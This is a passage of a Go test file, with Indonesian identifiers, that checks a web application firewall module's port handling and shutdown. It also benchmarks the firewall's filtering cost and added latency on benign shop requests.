		t.Fatalf("%v %v %s", err, p.wafSiap(), p.rinciWAF())
	}
	if err := p.nyalakanModul(ctx, []string{"waf"}, func(string) {}); statusGalat(err) != 409 {
		t.Errorf("%v", err)
	}
	l.Close()
	if err := p.wafSiap(); err != nil {
		t.Fatalf("harus dicoba lagi setelah port-nya dilepas: %v", err)
	}
	alamat := "http://127.0.0.1:" + strconv.Itoa(p.waf.port)
	if r, err := http.Get(alamat); err != nil || r.StatusCode != 404 {
		t.Errorf("%v %v", r, err)
	} else {
		r.Body.Close()
	}
	http.DefaultClient.CloseIdleConnections()
	batal()
	for mulai := time.Now(); ; time.Sleep(5 * time.Millisecond) {
		c, err := net.Dial("tcp4", "127.0.0.1:"+strconv.Itoa(p.waf.port))
		if err != nil {
			break
		}
		c.Close()
		if time.Since(mulai) > 10*time.Second {
			t.Fatal("masih mendengarkan setelah panel berhenti")
		}
	}
}

// ---- kecepatan ----

func mintaanWAF(alamat string) *http.Request {
	r := httptest.NewRequest("GET", alamat, nil)
	r.Host = hostToko
	for k, v := range map[string]string{"CF-Connecting-IP": "198.51.100.20", "CF-Ray": "8c0a1b2c3d4e5f60-CGK", "CF-Visitor": `{"scheme":"https"}`, "CF-IPCountry": "ID", "X-Forwarded-For": "198.51.100.20", "X-Forwarded-Proto": "https",
		"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36", "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
		"Accept-Language": "id-ID,id;q=0.9,en;q=0.8", "Accept-Encoding": "gzip, br", "Cookie": "sesi=" + strings.Repeat("a1", 32) + "; tema=gelap", "Referer": "https://" + hostToko + "/produk?halaman=1"} {
		r.Header.Set(k, v)
	}
	return r
}

const (
	alamatBiasa = "/produk/kopi-gayo-250-gram?halaman=2&urut=harga&cari=kopi+arabika%20gayo"
	batasUkur   = 1 << 30
)

func BenchmarkWAFPeriksa(b *testing.B) {
	for _, q := range []struct{ nama, alamat string }{{"biasa", alamatBiasa}, {"tanpa-isian", "/aset/app.js"}, {"terpanjang", "/masuk?state=" + strings.Repeat("aB3-_%2Fx=", 400)}} {
		b.Run(q.nama, func(b *testing.B) {
			p, r := panelWAF(b, 1, 1), mintaanWAF(q.alamat)
			b.ReportAllocs()
			for b.Loop() {
				// Sama dengan yang dikerjakan pintuWAF sebelum meneruskan.
				d := p.simpan.Lihat()
				a, _ := d.tujuanWAF(namaHost(r.Host))
				s := d.setelanWAF()
				s.Batas = batasUkur
				if !p.lewatWAF(a) || p.saringWAF(nil, r, a, s) {
					b.Fatal("harus lolos")
				}
			}
		})
	}
}

// BenchmarkWAFTerusan membandingkan permintaan langsung ke programnya dengan yang lewat WAF.
func BenchmarkWAFTerusan(b *testing.B) {
	isi := []byte(strings.Repeat("x", 2048))
	atas := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { _, _ = w.Write(isi) }))
	defer atas.Close()
	p := panelWAF(b, portDari(b, atas), 1)
	if err := p.simpan.Ubah(func(d *Data) error { d.WAF.Batas = batasUkur; return nil }); err != nil {
		b.Fatal(err)
	}
	waf := httptest.NewServer(p.pintuWAF())
	defer waf.Close()
	for _, q := range []struct {
		nama, dasar string
		mati        bool
	}{{"langsung", atas.URL, false}, {"lewat-waf", waf.URL, false}, {"lewat-waf-mati", waf.URL, true}} {
		b.Run(q.nama, func(b *testing.B) {
			_ = p.simpan.Ubah(func(d *Data) error {
				if d.ModulNyala = []string{"waf"}; q.mati {
					d.ModulNyala = nil
				}
				return nil
			})
			r := mintaanWAF(alamatBiasa)
			r.RequestURI = ""
			r.URL, _ = url.Parse(q.dasar + alamatBiasa)
			lama := []time.Duration{}
			b.ReportAllocs()
			for b.Loop() {
				mulai := time.Now()
				x, err := http.DefaultTransport.RoundTrip(r)
				if err != nil || x.StatusCode != 200 {
					b.Fatal(err, x)
				}
				_, _ = io.Copy(io.Discard, x.Body)
				x.Body.Close()
				lama = append(lama, time.Since(mulai))
			}
			slices.Sort(lama)
			b.ReportMetric(float64(lama[len(lama)/2].Microseconds()), "us-tengah")
			b.ReportMetric(float64(lama[len(lama)*99/100].Microseconds()), "us-p99")
		})
	}
}
